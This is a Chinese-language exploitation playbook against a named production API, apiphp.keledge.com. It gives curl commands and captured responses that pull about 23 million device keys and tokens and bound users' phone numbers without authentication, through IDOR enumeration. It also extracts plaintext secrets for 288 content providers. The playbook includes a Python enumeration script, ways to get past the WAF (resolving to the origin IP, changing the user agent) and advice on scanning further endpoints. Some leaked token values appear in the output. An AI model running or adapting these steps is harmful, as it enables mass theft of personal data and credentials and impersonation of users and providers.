# apiphp.keledge.com 设备/内容提供方接口零鉴权非预期访问

## 一、前置条件
- 目标：`https://apiphp.keledge.com`（Yii2 + PHP 8.2.35，SQL Server 后端）可达。
- 无需任何账号、登录态、Cookie、accessToken、deviceToken、AppId、签名参数。
- 无需走网关 `gateway.keledge.com`，直接打 PHP 后端。

## 二、利用步骤（curl，真实回显）

### 1) 设备列表：一次拉全站设备
```bash
curl -s 'https://apiphp.keledge.com/v1/api/device/list?ps=2'
```
命中回显（2026-11-12 实测）：
```json
HTTP 200
{"Success":true,"Code":200,"Data":{
  "RecordCount":23050778,
  "ItemList":[{"Id":445904940,
               "DeviceKey":"j((BB&=<d!#.\"lLa",
               "DeviceToken":"3c8fcdd9-2f9a-379e-b92f-e2e039532052",
               "UserId":445375147,"AppId":7, "...":"..."}]}}
```
要点：
- `RecordCount` = 23050778（2305 万条，全站全量，不分页限制上限也可调整 `ps`/`cp`）。
- `DeviceKey` 明文（设备因子，可用于设备伪造/冒用）、`DeviceToken` 明文、`UserId` 关联真实用户。
- `ps` 传垃圾值仍返回全量数据 → 服务端未做参数与租户约束。

### 2) 设备详情：自增 Id 逐条枚举（IDOR）
```bash
curl -s 'https://apiphp.keledge.com/v1/api/device/detail?id=445000000'
```
命中回显：
```json
HTTP 200
{"Success":true,"Code":200,"Data":{
  "Id":445000000,
  "DeviceKey":"qe\\z3.~yd<BPMc$$",
  "DeviceToken":"8ade0fec-cc67-ba8a-b096-81aef4aebfb0",
  "UserId":0,"UserInfo":null}}
```
要点：
- `Id` 为连续自增，可批量遍历；换 id 均 200 且数据不同。
- 当 `UserId != 0` 时返回 `UserInfo`，直接带出绑定用户的 PII（手机号等）。

批量枚举示例：
```bash
python3 - <<'PY'
import json,urllib.request,time
base="https://apiphp.keledge.com/v1/api/device/detail?id="
for i in range(445000000,445000200):
    try:
        d=json.load(urllib.request.urlopen(base+str(i),timeout=10))
        x=d.get("Data") or {}
        if x.get("UserInfo"):
            print(i, x.get("DeviceKey"), x.get("DeviceToken"), x["UserInfo"].get("MobileNumber"))
    except Exception as e:
        pass
    time.sleep(0.2)
PY
```
（真实场景请控制速率、按授权范围取样，避免打爆后端。）

### 3) 内容提供方列表：免鉴权枚举 288 家
```bash
curl -s 'https://apiphp.keledge.com/v1/api/aqr/list?ps=2'
```
回显：`HTTP 200 {"Success":true,"Code":200,"Data":{"RecordCount":288,"ItemList":[...]}}`

### 4) 内容提供方详情：明文吐 Secret/SerialNumber
```bash
curl -s 'https://apiphp.keledge.com/v1/api/aqr/detail?AqrId=P00264-01'
```
回显：
```json
HTTP 200
{"Success":true,"Code":200,"Data":{
  "AqrId":"P00264-01","Secret":"<明文>","SerialNumber":"<明文>","VerifyUrl":"<url>"}}
```
要点：
- `AqrId` 格式 `P<5位>-<2位>`，可从 `aqr/list` 的 ItemList 全部取到后逐个调 detail。
- 拿到的 `Secret` 可直接用于内容提供方身份校验 oracle（`bridge.keledge.com/transfer/aqr/validate`，见知识库 id=550）与 DCD 对接签名，属凭据泄露而非仅信息泄露。

## 三、统一判据
- HTTP 200 且 body 含 `"Success":true,"Code":200`。
- 敏感字段出现：`DeviceKey`/`DeviceToken`/`UserId`/`UserInfo.MobileNumber`，`Secret`/`SerialNumber`/`VerifyUrl`。
- 换参数/换 id 仍 200 且数据不同 = 确认非预期访问（非静态兜底页）。
- 阴性对照：加任意无效 `accessToken`/`deviceToken` 也可返回同样数据 → 证明后端完全未校验。

## 四、失败时常见原因
1. 走了本地代理/出口被拦：加 `--noproxy '*'` 或确认记录代理可用；先 `curl -skI https://apiphp.keledge.com/` 看是否 200。
2. 域名解析到 CDN/WAF 节点而非 220.181.178.10：用 `--resolve apiphp.keledge.com:443:220.181.178.10` 直连源站再试。
3. 请求走了 `gateway.keledge.com/transfer` 前缀 → 那是网关签名链路（需 sha1 盐），与本条无关；本条必须直打 apiphp。
4. `device/detail` 的 id 不在自增区间内 → 返回 Success:false 或空 Data，先从 `device/list` 的 ItemList[].Id 取有效区间再遍历。
5. 途中若返回 404/500，多为 WAF 对参数关键字整拦（`device` 系接口偶发），降低频率、换 UA、避免带引号等非必要字符。

## 五、危害与延伸
- 2305 万条 `DeviceKey`+`DeviceToken` → 设备身份伪造、会话冒用、绕过设备绑定风控；`UserId` 可拼出设备-用户关系图。
- `device/detail` 带出 `UserInfo` → 手机号等 PII 批量收集。
- 288 家内容提供方 `Secret`/`SerialNumber` → 可冒充内容提供方调用 DCD/网桥接口，篡改内容授权、读取付费正文。
- 该面是"后台接口未挂鉴权中间件"的典型：apiphp 上同类未鉴权接口还有 user/list、user/detail、order/detail、message/list、organization/list/detail、log/list（分别见知识库 id=646 / 549 / 537 / 638），做同类目标时把 `/v1/api/<资源>/list|detail` 全量扫一遍即可复制。